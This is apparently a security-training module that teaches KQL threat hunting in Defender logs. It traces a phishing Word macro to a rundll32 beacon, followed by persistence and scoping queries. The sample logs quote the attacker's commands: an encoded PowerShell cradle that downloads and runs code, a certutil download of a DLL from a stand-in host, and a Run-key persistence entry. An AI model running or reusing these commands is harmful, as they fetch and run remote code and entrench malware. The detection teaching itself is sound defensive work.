---
title: "K4: From phishing to beacon"
group: "Part 3: Endpoints and servers"
summary: Follow a malicious Word document through Microsoft Defender's endpoint tables - Office starting PowerShell, decoding the hidden command, the download, the process tree, a Run key for persistence, and a beacon calling home every five minutes - then measure how far it spread.
---
## What you'll investigate

The network team spots a laptop, `ws-07`, talking to an address nobody recognises, `198.51.100.77`, day and night. Defender for Endpoint was on the laptop, so every process start, network connection and registry change is in its tables. In this module you'll start from that one connection and work out how the machine got infected, what's running, how it survives a reboot, and whether any other machine is affected.

The project, **k4-from-phishing-to-beacon**, is six queries, one for each link in the chain, ending with a check of every other device.

## What you'll learn

- Defender's tables: `DeviceProcessEvents`, `DeviceNetworkEvents`, `DeviceRegistryEvents`, and their `Timestamp` column
- parent and child processes, and reading a process tree from `ProcessId` and `InitiatingProcessId`
- decoding Base64 PowerShell with `extract()` and `base64_decode_tostring()`
- spotting a beacon from the regularity of its connections, with `prev()` and a coefficient of variation
- `union` with a label per check to scope the blast radius

## Step 1: the connection

Start with what you were given. Everything `ws-07` sent to the address, grouped by the process that made the connection:

```kql
DeviceNetworkEvents
| where DeviceName == "ws-07.corp.example.org" and RemoteIP == "198.51.100.77"
| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp), Urls = make_set(RemoteUrl) by InitiatingProcessFileName
| sort by First asc
```

```text
InitiatingProcessFileName | Connections | First                | Last                 | Urls
--------------------------+-------------+----------------------+----------------------+---------------------------
powershell.exe            |           1 | 2026-12-10T14:21:28Z | 2026-12-10T14:21:28Z | ["cdn-update.example.net"]
certutil.exe              |           1 | 2026-12-10T14:21:48Z | 2026-12-10T14:21:48Z | ["cdn-update.example.net"]
rundll32.exe              |         512 | 2026-12-10T14:22:17Z | 2026-12-12T08:58:46Z | ["cdn-update.example.net"]
(3 rows)
```

Three programs talked to it, one after another, in the space of a minute, starting at 14:21 on 10 December:

1. `powershell.exe`, once
2. `certutil.exe`, once
3. `rundll32.exe`, **512 times** over almost two days

PowerShell and certutil are Windows tools; `rundll32.exe` runs code from a DLL. None of them should be making web connections on a normal laptop. The questions are: what started PowerShell, and which DLL is rundll32 running?

## Step 2: who started PowerShell?

Every process row says which process started it (`InitiatingProcessFileName`). Look at PowerShell on this device around that time:

```kql
DeviceProcessEvents
| where DeviceName == "ws-07.corp.example.org" and FileName =~ "powershell.exe"
| where Timestamp between (datetime(2026-12-10 14:00) .. datetime(2026-12-10 15:00))
| project Timestamp, AccountName, Parent = InitiatingProcessFileName, ParentCommandLine = InitiatingProcessCommandLine, ProcessCommandLine
```

```text
Timestamp            | AccountName | Parent      | ParentCommandLine | ProcessCommandLine
---------------------+-------------+-------------+-------------------+------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:21:26Z | hana        | WINWORD.EXE | WINWORD.EXE       | powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHUAcABkAGEAdABlAC4AZQB4AGEAbQBwAGwAZQAuAG4AZQB0AC8AYQAnACkA
(1 row)
```

**Word** started it. And the command line ends in a long block of letters after `-enc`, with `-nop -w hidden`: no profile, no window. Word starting a hidden PowerShell is about as clear a sign of a malicious document as you'll ever get. Is it only this machine?

```kql
let office = dynamic(["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe"]);
let shells = dynamic(["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe"]);
DeviceProcessEvents
| where InitiatingProcessFileName in~ (office) and FileName in~ (shells)
| project Timestamp, DeviceName, AccountName, Parent = InitiatingProcessFileName, FileName, ProcessId
```

```text
Timestamp            | DeviceName             | AccountName | Parent      | FileName       | ProcessId
---------------------+------------------------+-------------+-------------+----------------+----------
2026-12-10T14:21:26Z | ws-07.corp.example.org | hana        | WINWORD.EXE | powershell.exe |     20981
(1 row)
```

Only once, in two weeks, across twelve laptops. Good: this is a hunt you can keep as a detection.

## Step 3: what did PowerShell run?

`-enc` (short for `-EncodedCommand`) takes the command as Base64 of UTF-16 text. Pull out the Base64 with a regular expression, decode it, and drop the zero bytes that UTF-16 puts between the letters:

```kql
DeviceProcessEvents
| where FileName in~ ("powershell.exe", "pwsh.exe") and ProcessCommandLine has "-enc"
| extend Encoded = extract(@"(?i)-enc\w*\s+([A-Za-z0-9+/=]{20,})", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\0", "")
| project Timestamp, DeviceName, Decoded
```

```text
Timestamp            | DeviceName             | Decoded
---------------------+------------------------+----------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | IEX (New-Object Net.WebClient).DownloadString('https://cdn-update.example.net/a')
(1 row)
```

`IEX (New-Object Net.WebClient).DownloadString(...)`: download a script from the attacker's server and run it in memory (`IEX` is `Invoke-Expression`). The script itself never touches the disk, which is why the process tree in the next step matters.

## Step 4: the process tree

List every process on the laptop in the minutes after the document opened, with its process ID and its parent's ID:

```kql
let device = "ws-07.corp.example.org";
let start = datetime(2026-12-10 14:18);
DeviceProcessEvents
| where DeviceName == device and Timestamp between (start .. start + 15m)
| project Timestamp, ProcessId, FileName, ParentId = InitiatingProcessId, Parent = InitiatingProcessFileName
| sort by Timestamp asc
```

```text
Timestamp            | ProcessId | FileName       | ParentId | Parent
---------------------+-----------+----------------+----------+---------------
2026-12-10T14:18:07Z |     20942 | OUTLOOK.EXE    |     1496 | explorer.exe
2026-12-10T14:21:07Z |     20950 | WINWORD.EXE    |    20942 | OUTLOOK.EXE
2026-12-10T14:21:26Z |     20981 | powershell.exe |    20950 | WINWORD.EXE
2026-12-10T14:21:47Z |     21007 | certutil.exe   |    20981 | powershell.exe
2026-12-10T14:22:10Z |     21034 | rundll32.exe   |    20981 | powershell.exe
2026-12-10T14:22:37Z |     21059 | reg.exe        |    20981 | powershell.exe
2026-12-10T14:23:07Z |     21093 | whoami.exe     |    21034 | rundll32.exe
2026-12-10T14:23:21Z |     21101 | nltest.exe     |    21034 | rundll32.exe
(8 rows)
```

Match each `ParentId` to an earlier `ProcessId` and the tree draws itself:

```text
OUTLOOK.EXE (20942)
└── WINWORD.EXE (20950)            opened Invoice_Dec2026.docm from an email
    └── powershell.exe (20981)     hidden, encoded: download and run a script
        ├── certutil.exe (21007)   download a.dll into AppData\Roaming
        ├── rundll32.exe (21034)   run a.dll: this is the implant
        │   ├── whoami.exe (21093) who am I?
        │   └── nltest.exe (21101) which domains trust this one?
        └── reg.exe (21059)        make a.dll start at every logon
```

Look at the full command lines of the interesting ones:

```kql
DeviceProcessEvents
| where DeviceName == "ws-07.corp.example.org" and ProcessId in (20950, 21007, 21034, 21059)
| where Timestamp between (datetime(2026-12-10 14:18) .. datetime(2026-12-10 14:33))
| project Timestamp, FileName, ProcessCommandLine
| sort by Timestamp asc
```

```text
Timestamp            | FileName     | ProcessCommandLine
---------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:21:07Z | WINWORD.EXE  | "WINWORD.EXE" /n "C:\Users\hana\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q4KX2\Invoice_Dec2026.docm"
2026-12-10T14:21:47Z | certutil.exe | certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll C:\Users\hana\AppData\Roaming\a.dll
2026-12-10T14:22:10Z | rundll32.exe | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
2026-12-10T14:22:37Z | reg.exe      | reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDriveSync /d "rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start" /f
(4 rows)
```

The document was an **invoice with macros** (`.docm`) opened straight from Outlook's attachment cache: the classic phishing pattern. And `certutil -urlcache -split -f` is a well-known trick for downloading a file with a tool that's on every Windows machine.

> [!NOTE]
> Process IDs are reused once a process ends, so always keep the device and a narrow time window in the filter when you match on them. Defender also gives each process a creation time (`ProcessCreationTime`) that makes the pair unique; the sample table leaves it out to stay small.

## Step 5: the beacon

`rundll32.exe` connected 512 times. Malware that "phones home" on a timer is called a **beacon**. To tell a beacon from a busy browser, measure the gaps between each process's connections to each destination, and see how much they vary:

```kql
DeviceNetworkEvents
| sort by DeviceName asc, InitiatingProcessFileName asc, RemoteIP asc, Timestamp asc
| extend SameFlow = DeviceName == prev(DeviceName) and InitiatingProcessFileName == prev(InitiatingProcessFileName) and RemoteIP == prev(RemoteIP)
| extend GapSec = iff(SameFlow, (Timestamp - prev(Timestamp)) / 1s, real(null))
| where isnotnull(GapSec)
| summarize Connections = count(), AvgGap = avg(GapSec), StDev = stdev(GapSec), First = min(Timestamp), Last = max(Timestamp)
    by DeviceName, InitiatingProcessFileName, RemoteIP
| where Connections >= 20
| extend Jitter = round(StDev / AvgGap, 2), AvgGapSec = round(AvgGap)
| where Jitter < 0.2
| project DeviceName, InitiatingProcessFileName, RemoteIP, Connections, AvgGapSec, Jitter, First, Last
```

```text
DeviceName             | InitiatingProcessFileName | RemoteIP      | Connections | AvgGapSec | Jitter | First                | Last
-----------------------+---------------------------+---------------+-------------+-----------+--------+----------------------+---------------------
ws-07.corp.example.org | rundll32.exe              | 198.51.100.77 |         511 |       300 |   0.06 | 2026-12-10T14:27:29Z | 2026-12-12T08:58:46Z
(1 row)
```

How it works:

- **Sort** by device, process, destination and time, so each "flow" is a run of rows in time order.
- **`prev()`** gives the previous row's values. `SameFlow` is true only when the previous row is the same flow, so a gap is never measured across two different ones.
- **`Jitter`** is the standard deviation divided by the average gap (the coefficient of variation). A beacon checks in every 300 seconds, plus or minus a little random jitter to look less regular: 0.06. Browsers and mail are well above 1.

The hunt runs across **every** device and process, and only the beacon comes out. It found the infection without knowing the address.

When did it stop? `Last` is 08:58 on 12 December. That needs explaining as much as the start: was the laptop switched off, taken off the network, or did the attacker move on? In a real case you'd check the device's own timeline and ask IT.

## Step 6: surviving a reboot

`reg.exe` added something to a `Run` key, which Windows runs at every logon:

```kql
DeviceRegistryEvents
| where RegistryKey has @"\CurrentVersion\Run"
| summarize Changes = count(), Devices = dcount(DeviceName), Values = make_set(RegistryValueName) by InitiatingProcessFileName
```

```text
InitiatingProcessFileName | Changes | Devices | Values
--------------------------+---------+---------+-----------------
ms-teams.exe              |      12 |      12 | ["ms-teams"]
reg.exe                   |       1 |       1 | ["OneDriveSync"]
(2 rows)
```

Teams adds itself to the Run key on every laptop: that's normal, and it's the kind of thing you learn by looking first. Leave it out, and what's left is the attacker's entry, named `OneDriveSync` to look harmless:

```kql
DeviceRegistryEvents
| where RegistryKey has @"\CurrentVersion\Run"
| where InitiatingProcessFileName !in~ ("ms-teams.exe", "onedrive.exe")
| project Timestamp, DeviceName, RegistryValueName, RegistryValueData, InitiatingProcessFileName
```

```text
Timestamp            | DeviceName             | RegistryValueName | RegistryValueData                                      | InitiatingProcessFileName
---------------------+------------------------+-------------------+--------------------------------------------------------+--------------------------
2026-12-10T14:22:37Z | ws-07.corp.example.org | OneDriveSync      | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start | reg.exe
(1 row)
```

## Step 7: how far did it spread?

The last question is always "who else?". Check every device for each piece of evidence: the address, the DLL and the document. One `union` with a label per check gives a single answer:

```kql
let badIp = "198.51.100.77";
union
    (DeviceNetworkEvents | where RemoteIP == badIp | summarize Rows = count() by DeviceName | extend Evidence = "connected to 198.51.100.77"),
    (DeviceProcessEvents | where ProcessCommandLine has "a.dll" | summarize Rows = count() by DeviceName | extend Evidence = "ran or fetched a.dll"),
    (DeviceProcessEvents | where ProcessCommandLine has "Invoice_Dec2026.docm" | summarize Rows = count() by DeviceName | extend Evidence = "opened Invoice_Dec2026.docm")
| project DeviceName, Evidence, Rows
| sort by DeviceName asc, Evidence asc
```

```text
DeviceName             | Evidence                    | Rows
-----------------------+-----------------------------+-----
ws-07.corp.example.org | connected to 198.51.100.77  |  514
ws-07.corp.example.org | opened Invoice_Dec2026.docm |    1
ws-07.corp.example.org | ran or fetched a.dll        |    3
(3 rows)
```

Only `ws-07`. The response: isolate the laptop (Defender can do it in one click), collect the DLL for analysis, block `198.51.100.77` and `cdn-update.example.net` at the firewall and proxy, find the email (and everyone else who received it) in the mail logs, remove it from every mailbox, reset hana's password and sessions in case the implant took them, and rebuild the laptop. Then check what `nltest /domain_trusts` might have been preparing for.

## Practice

**1.** How many processes did `rundll32.exe` (process 21034) start on `ws-07`, and what were they?

:::solution
```kql
DeviceProcessEvents
| where DeviceName == "ws-07.corp.example.org" and InitiatingProcessId == 21034
| where Timestamp between (datetime(2026-12-10 14:20) .. datetime(2026-12-10 15:00))
| project Timestamp, FileName, ProcessCommandLine
```

```text
Timestamp            | FileName   | ProcessCommandLine
---------------------+------------+--------------------------
2026-12-10T14:23:07Z | whoami.exe | whoami.exe /groups
2026-12-10T14:23:21Z | nltest.exe | nltest.exe /domain_trusts
(2 rows)
```
:::

**2.** Count the beacon's connections per hour on 11 December. Is it steady all day, or does it stop at night like a person would?

:::solution
```kql
DeviceNetworkEvents
| where InitiatingProcessFileName == "rundll32.exe"
| where Timestamp between (datetime(2026-12-11) .. datetime(2026-12-12))
| summarize Connections = count() by Hour = bin(Timestamp, 1h)
| summarize Hours = count(), Min = min(Connections), Max = max(Connections)
```

```text
Hours | Min | Max
------+-----+----
   24 |  11 |  13
(1 row)
```

Every hour of the day, 11 to 13 connections: a timer doesn't sleep.
:::

**3.** Find every process anywhere whose command line points into a user's `AppData` folder, other than the usual apps. What do you find?

:::solution
```kql
DeviceProcessEvents
| where ProcessCommandLine has "AppData" and FileName !in~ ("Code.exe", "ms-teams.exe")
| project Timestamp, DeviceName, FileName, ProcessCommandLine
```

```text
Timestamp            | DeviceName             | FileName     | ProcessCommandLine
---------------------+------------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:21:07Z | ws-07.corp.example.org | WINWORD.EXE  | "WINWORD.EXE" /n "C:\Users\hana\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q4KX2\Invoice_Dec2026.docm"
2026-12-10T14:21:47Z | ws-07.corp.example.org | certutil.exe | certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll C:\Users\hana\AppData\Roaming\a.dll
2026-12-10T14:22:10Z | ws-07.corp.example.org | rundll32.exe | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
2026-12-10T14:22:37Z | ws-07.corp.example.org | reg.exe      | reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDriveSync /d "rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start" /f
(4 rows)
```
:::

**4.** Write a detection for "`certutil.exe` with `-urlcache` or `-decode`" that returns one row per device with the URLs it fetched.

:::solution
```kql
DeviceProcessEvents
| where FileName =~ "certutil.exe" and ProcessCommandLine has_any ("urlcache", "decode")
| extend Url = extract(@"(https?://\S+)", 1, ProcessCommandLine)
| summarize Runs = count(), Urls = make_set(Url), First = min(Timestamp) by DeviceName, AccountName
```

```text
DeviceName             | AccountName | Runs | Urls                                     | First
-----------------------+-------------+------+------------------------------------------+---------------------
ws-07.corp.example.org | hana        |    1 | ["https://cdn-update.example.net/a.dll"] | 2026-12-10T14:21:47Z
(1 row)
```
:::

## Project solution

> [!PROJECT]
> **k4-from-phishing-to-beacon**: the chain from document to beacon as six queries, with `expected.txt` and `check.sh`.

```text
k4-from-phishing-to-beacon/
├── check.sh
├── expected.txt
└── hunts/
    ├── 01-office-spawns-shell.kql
    ├── 02-decoded-powershell.kql
    ├── 03-process-tree.kql
    ├── 04-beacon.kql
    ├── 05-persistence.kql
    └── 06-blast-radius.kql
```

```kql
// Office apps starting a shell or script host
let office = dynamic(["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe"]);
let shells = dynamic(["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe"]);
DeviceProcessEvents
| where InitiatingProcessFileName in~ (office) and FileName in~ (shells)
| project Timestamp, DeviceName, AccountName, Parent = InitiatingProcessFileName, FileName, ProcessId
```

```text
Timestamp            | DeviceName             | AccountName | Parent      | FileName       | ProcessId
---------------------+------------------------+-------------+-------------+----------------+----------
2026-12-10T14:21:26Z | ws-07.corp.example.org | hana        | WINWORD.EXE | powershell.exe |     20981
(1 row)
```

```kql
// Encoded PowerShell, decoded
DeviceProcessEvents
| where FileName in~ ("powershell.exe", "pwsh.exe") and ProcessCommandLine has "-enc"
| extend Encoded = extract(@"(?i)-enc\w*\s+([A-Za-z0-9+/=]{20,})", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\0", "")
| project Timestamp, DeviceName, Decoded
```

```text
Timestamp            | DeviceName             | Decoded
---------------------+------------------------+----------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | IEX (New-Object Net.WebClient).DownloadString('https://cdn-update.example.net/a')
(1 row)
```

```kql
// Every process on the device in the 15 minutes after the document opened, with its parent
let device = "ws-07.corp.example.org";
let start = datetime(2026-12-10 14:18);
DeviceProcessEvents
| where DeviceName == device and Timestamp between (start .. start + 15m)
| project Timestamp, ProcessId, FileName, ParentId = InitiatingProcessId, Parent = InitiatingProcessFileName
| sort by Timestamp asc
```

```text
Timestamp            | ProcessId | FileName       | ParentId | Parent
---------------------+-----------+----------------+----------+---------------
2026-12-10T14:18:07Z |     20942 | OUTLOOK.EXE    |     1496 | explorer.exe
2026-12-10T14:21:07Z |     20950 | WINWORD.EXE    |    20942 | OUTLOOK.EXE
2026-12-10T14:21:26Z |     20981 | powershell.exe |    20950 | WINWORD.EXE
2026-12-10T14:21:47Z |     21007 | certutil.exe   |    20981 | powershell.exe
2026-12-10T14:22:10Z |     21034 | rundll32.exe   |    20981 | powershell.exe
2026-12-10T14:22:37Z |     21059 | reg.exe        |    20981 | powershell.exe
2026-12-10T14:23:07Z |     21093 | whoami.exe     |    21034 | rundll32.exe
2026-12-10T14:23:21Z |     21101 | nltest.exe     |    21034 | rundll32.exe
(8 rows)
```

```kql
// Connections on a timer: many connections, gaps that barely vary
DeviceNetworkEvents
| sort by DeviceName asc, InitiatingProcessFileName asc, RemoteIP asc, Timestamp asc
| extend SameFlow = DeviceName == prev(DeviceName) and InitiatingProcessFileName == prev(InitiatingProcessFileName) and RemoteIP == prev(RemoteIP)
| extend GapSec = iff(SameFlow, (Timestamp - prev(Timestamp)) / 1s, real(null))
| where isnotnull(GapSec)
| summarize Connections = count(), AvgGap = avg(GapSec), StDev = stdev(GapSec), First = min(Timestamp), Last = max(Timestamp)
    by DeviceName, InitiatingProcessFileName, RemoteIP
| where Connections >= 20
| extend Jitter = round(StDev / AvgGap, 2), AvgGapSec = round(AvgGap)
| where Jitter < 0.2
| project DeviceName, InitiatingProcessFileName, RemoteIP, Connections, AvgGapSec, Jitter, First, Last
```

```text
DeviceName             | InitiatingProcessFileName | RemoteIP      | Connections | AvgGapSec | Jitter | First                | Last
-----------------------+---------------------------+---------------+-------------+-----------+--------+----------------------+---------------------
ws-07.corp.example.org | rundll32.exe              | 198.51.100.77 |         511 |       300 |   0.06 | 2026-12-10T14:27:29Z | 2026-12-12T08:58:46Z
(1 row)
```

```kql
// Run keys set by anything other than the apps that normally do it
DeviceRegistryEvents
| where RegistryKey has @"\CurrentVersion\Run"
| where InitiatingProcessFileName !in~ ("ms-teams.exe", "onedrive.exe")
| project Timestamp, DeviceName, RegistryValueName, RegistryValueData, InitiatingProcessFileName
```

```text
Timestamp            | DeviceName             | RegistryValueName | RegistryValueData                                      | InitiatingProcessFileName
---------------------+------------------------+-------------------+--------------------------------------------------------+--------------------------
2026-12-10T14:22:37Z | ws-07.corp.example.org | OneDriveSync      | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start | reg.exe
(1 row)
```

```kql
// Is anything else talking to the attacker, running the DLL, or opening the same document?
let badIp = "198.51.100.77";
union
    (DeviceNetworkEvents | where RemoteIP == badIp | summarize Rows = count() by DeviceName | extend Evidence = "connected to 198.51.100.77"),
    (DeviceProcessEvents | where ProcessCommandLine has "a.dll" | summarize Rows = count() by DeviceName | extend Evidence = "ran or fetched a.dll"),
    (DeviceProcessEvents | where ProcessCommandLine has "Invoice_Dec2026.docm" | summarize Rows = count() by DeviceName | extend Evidence = "opened Invoice_Dec2026.docm")
| project DeviceName, Evidence, Rows
| sort by DeviceName asc, Evidence asc
```

```text
DeviceName             | Evidence                    | Rows
-----------------------+-----------------------------+-----
ws-07.corp.example.org | connected to 198.51.100.77  |  514
ws-07.corp.example.org | opened Invoice_Dec2026.docm |    1
ws-07.corp.example.org | ran or fetched a.dll        |    3
(3 rows)
```

`expected.txt`:

```text
== 01-office-spawns-shell.kql ==
Timestamp            | DeviceName             | AccountName | Parent      | FileName       | ProcessId
---------------------+------------------------+-------------+-------------+----------------+----------
2026-12-10T14:21:26Z | ws-07.corp.example.org | hana        | WINWORD.EXE | powershell.exe |     20981
(1 row)

== 02-decoded-powershell.kql ==
Timestamp            | DeviceName             | Decoded
---------------------+------------------------+----------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | IEX (New-Object Net.WebClient).DownloadString('https://cdn-update.example.net/a')
(1 row)

== 03-process-tree.kql ==
Timestamp            | ProcessId | FileName       | ParentId | Parent
---------------------+-----------+----------------+----------+---------------
2026-12-10T14:18:07Z |     20942 | OUTLOOK.EXE    |     1496 | explorer.exe
2026-12-10T14:21:07Z |     20950 | WINWORD.EXE    |    20942 | OUTLOOK.EXE
2026-12-10T14:21:26Z |     20981 | powershell.exe |    20950 | WINWORD.EXE
2026-12-10T14:21:47Z |     21007 | certutil.exe   |    20981 | powershell.exe
2026-12-10T14:22:10Z |     21034 | rundll32.exe   |    20981 | powershell.exe
2026-12-10T14:22:37Z |     21059 | reg.exe        |    20981 | powershell.exe
2026-12-10T14:23:07Z |     21093 | whoami.exe     |    21034 | rundll32.exe
2026-12-10T14:23:21Z |     21101 | nltest.exe     |    21034 | rundll32.exe
(8 rows)

== 04-beacon.kql ==
DeviceName             | InitiatingProcessFileName | RemoteIP      | Connections | AvgGapSec | Jitter | First                | Last
-----------------------+---------------------------+---------------+-------------+-----------+--------+----------------------+---------------------
ws-07.corp.example.org | rundll32.exe              | 198.51.100.77 |         511 |       300 |   0.06 | 2026-12-10T14:27:29Z | 2026-12-12T08:58:46Z
(1 row)

== 05-persistence.kql ==
Timestamp            | DeviceName             | RegistryValueName | RegistryValueData                                      | InitiatingProcessFileName
---------------------+------------------------+-------------------+--------------------------------------------------------+--------------------------
2026-12-10T14:22:37Z | ws-07.corp.example.org | OneDriveSync      | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start | reg.exe
(1 row)

== 06-blast-radius.kql ==
DeviceName             | Evidence                    | Rows
-----------------------+-----------------------------+-----
ws-07.corp.example.org | connected to 198.51.100.77  |  514
ws-07.corp.example.org | opened Invoice_Dec2026.docm |    1
ws-07.corp.example.org | ran or fetched a.dll        |    3
(3 rows)
```

> [!CHALLENGE]
> Real attackers randomise their beacons more, with jitter of 30% or even 50%. Lower the bar to `Jitter < 0.5` and see what else comes out. Then make the hunt stricter in a different way: a beacon also talks at night and at weekends. Add a column for the share of connections outside 08:00 to 18:00 UTC, and keep flows where it's above 30%.

## Quick reference

| Question | KQL |
|---|---|
| who started this process? | `InitiatingProcessFileName`, `InitiatingProcessCommandLine`, `InitiatingProcessId` |
| what did this process start? | `where InitiatingProcessId == <pid>` on the same device, in a short window |
| Office starting a shell | `InitiatingProcessFileName in~ (office) and FileName in~ (shells)` |
| decode `-enc` | `replace_string(base64_decode_tostring(B64), "\0", "")` |
| gaps between events | `sort by Key, Timestamp asc \| extend Gap = Timestamp - prev(Timestamp)` |
| regularity | `stdev(Gap) / avg(Gap)` (low means a timer) |
| Run keys | `DeviceRegistryEvents \| where RegistryKey has @"\CurrentVersion\Run"` |
| who else? | `union` one check per piece of evidence, labelled |

## Self-check

1. Why is Word starting PowerShell such a strong signal?
2. What does `-enc` hide, and why are the decoded bytes separated by zeros?
3. Why does the beacon hunt check `SameFlow` before measuring a gap?
4. What does a jitter of 0.06 mean?
5. Why did you look at all Run-key changes before filtering out Teams?

:::answer
1. Word has no normal reason to start a shell. When it does, it's almost always a macro or exploit in a document.
2. The PowerShell command, encoded as Base64. PowerShell encodes the text as UTF-16, which stores ordinary letters as two bytes, one of them zero.
3. Because all flows are sorted into one list; without the check, the first connection of a flow would be measured against the last connection of a different one.
4. The gaps between connections vary by only 6% of their average: almost perfectly regular, like a timer.
5. To learn what's normal first. Filtering out a program without checking can hide an attacker who named their entry after it; looking first tells you which entries are legitimate and why.
:::
